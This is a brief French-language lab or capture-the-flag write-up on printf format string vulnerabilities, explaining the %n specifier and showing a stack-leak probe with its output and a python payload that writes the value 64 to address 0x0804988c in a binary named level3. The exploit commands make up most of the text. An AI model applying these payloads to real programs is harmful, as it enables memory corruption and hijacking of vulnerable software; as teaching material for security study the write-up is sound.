Ici on va voir le format string via printf:

format string : 


printf:

%n
Le nombre de caractères déjà écrits est stocké dans l'entier indiqué par l'argument pointeur de type int *. Aucun argument n'est converti.


Exemple de format string:
     adresse ou va modifier son contenu(s4) +    buffer pour la taille   + l adresse se situe au 4eme element de la stack



python -c 'print "AAAA" + "%x " * 5' | ./level3
AAAA200 b7fd1ac0 b7ff37d0 41414141 25207825

python -c 'print "\x8c\x98\x04\x08" +           "A"*60 +                  "%4$n"'


Ici on ecrit la valeur 64 à l'emplacement 0x0804988c

On affecte la valeur 64 a cette adress



https://repo.zenk-security.com/Techniques%20d.attaques%20%20.%20%20Failles/Les%20failles%20Format%20String.pdf